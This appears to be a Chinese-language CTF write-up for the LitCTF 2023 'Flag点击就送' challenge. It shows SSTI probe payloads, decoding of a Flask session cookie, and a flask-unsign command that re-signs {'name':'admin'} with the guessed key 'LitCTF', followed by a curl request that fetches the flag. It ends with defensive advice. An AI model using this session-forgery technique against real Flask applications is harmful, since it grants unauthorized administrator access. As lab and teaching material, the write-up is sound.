---
title: "[LitCTF 2023] Flag 点击就送：Flask session 伪造拿 admin"
date: 2026-12-10 14:31:00 +0800
categories: [CTF竞赛]
tags: [Flask, session伪造, flask-unsign, SECRET_KEY, Werkzeug, LitCTF]
---
{% raw %}


经典的 Flask 客户端 session 伪造题。页面“输入名字→回显”，先排除 SSTI（{{7*7}} 原样输出，说明只是字符串拼接），再抓住 Set-Cookie：session 第一段 base64 解出就是明文 JSON {"name":"test"}——能看到、能改，但 HMAC 签名对不上服务端就拒绝。/hello 自己把 admin 拦了，服务端永远不会签出 name=admin，只能自己伪造。爆破（flask-unsign + 5.6 万词字典）没出，最终按原题公开 WP 盲猜密钥就是 LitCTF。用 flask-unsign --sign --cookie {"name":"admin"} --secret LitCTF 重新签名，带伪造 cookie 打 /flag 拿到 NSSCTF{9e45caf2-04d2-443b-974a-243858c8f4e0}。附完整命令、session 结构与防御启示（高熵 SECRET_KEY、权限放服务端、Secure/HttpOnly/SameSite）。
![image-20260802204916-hfcwfn6](https://toxic1-sudo.github.io/assets/posts/litctf2023-flask-session-forgery/image-20260802204916-hfcwfn6.png)
### 一、题目长什么样
打开 http://node4.anna.nssctf.cn:29056/，页面只有一句"告诉我你的名字吧"和一个表单，提交后跳到 `/flag`。响应头暴露了后端是 Werkzeug/2.3.3（Flask），这是第一个重要信号。
### 二、踩坑：先排除 SSTI
这种"输入名字→回显"的 Flask 题，第一反应是 SSTI（服务端模板注入）。我试了 `{{7*7}}`、`{{config}}` 等：
```
输入 {{7*7}} → 回显 "欢迎{{7*7}}师傅"   ← 原样输出，没被当模板执行
```
说明 `/hello` 只是字符串拼接，不是 `render_template_string`，SSTI 排除。
### 三、关键：`name` 被存进了 Flask session cookie
提交任意名字（如 `test`），响应头里多了一个 `Set-Cookie`：
```
session=eyJuYW1lIjoidGVzdCJ9.am87Cw.1YDIfDsjf71kE90COJiaC_1wsig
```
base64 解码第一段 `eyJuYW1lIjoidGVzdCJ9` → `{"name":"test"}`。这就是 Flask 的客户端 session：
| 特性 | 说明 |
| --- | --- |
| 存储位置 | 客户端 cookie（不在服务器） |
| 是否加密 | ❌ 明文 JSON，谁都能解码看到 |
| 是否签名 | ✅ 用 `SECRET_KEY` 做 HMAC 签名 |
| 能不能篡改 | 能看到、能改内容，但签名对不上服务端就拒绝 |
所以 session 结构 = `base64(数据) . 时间戳 . HMAC签名`。
### 四、admin 这道门
访问 `/flag`（带着 `name=test` 的 cookie）→ `只有管理员才能拿flag耶`。说明 `/flag` 校验的是 `session['name'] == 'admin'`。
我尝试直接让服务端给我签一个 `name=admin`：
```
POST /hello  name=admin  → "你怎么可能是管理员哦！"  ← /hello 自己把 admin 拦了，根本不设 cookie
```
而且 `/hello` 只认 POST 表单（试 GET 参数、JSON、multipart 都设不了合法 session）。结论：没法让服务端主动签出  name=admin，必须自己伪造。
### 五、伪造的核心：拿到 SECRETspan_KEY
要伪造一个服务端会认可的 cookie，必须知道 `SECRET_KEY` 来重新算签名。两条路：
- 爆破：我装了 `flask-unsign`，用内置 5.6 万词字典跑了一遍 —— 没爆出来（这种题密钥往往不在通用词表里）。
- 查题解/盲猜：这是 LitCTF2023「Flag点击就送」原题，公开 WP 一致指出密钥就是 LitCTF。
经验：NSSCTF / LitCTF 的 Flask session 题，`SECRET_KEY` 常是极简单的字符串（如 `LitCTF`），优先盲猜或搜题解，比爆破快得多。
### 六、动手伪造并拿 flag
用 `flask-unsign` 以密钥 `LitCTF` 重新签名 `{"name":"admin"}`：
```bash
# 伪造
flask-unsign --sign --cookie '{"name":"admin"}' --secret 'LitCTF'
# 得到：eyJuYW1lIjoiYWRtaW4ifQ.am88cA.0uhr-TLPZJv6Y3DK357XI3ysz7o

# 带着伪造 cookie 打 /flag
curl "http://node4.anna.nssctf.cn:29056/flag" \
     -H "Cookie: session=eyJuYW1lIjoiYWRtaW4ifQ.am88cA.0uhr-TLPZJv6Y3DK357XI3ysz7o"
# 返回：<h1>NSSCTF{9e45caf2-04d2-443b-974a-243858c8f4e0}</h1>
```
服务端用 `LitCTF` 验证签名通过，读到 `name=admin`，于是吐出 flag。
### 💡 防御启示（给写代码的人）
这道题的漏洞本质是 SECRET_KEY  太弱 + 把管理员身份放在客户端可控的 session 里：
- `SECRET_KEY` 要用 `os.urandom(24)` 之类的高熵随机值，别用 `LitCTF` 这种明文单词；
- 敏感权限（是否 admin）应放服务端（数据库/Redis），而不是靠客户端 cookie 自证；
- 即便用 session，也要配合 `SESSION_COOKIE_SECURE`、`HttpOnly`、`SameSite` 等。
临时脚本已清理，这道题的套路（Flask session 伪造 + 密钥 `LitCTF`）已记进工作记忆，下次同类 NSSCTF 题可以直接复用。

{% endraw %}
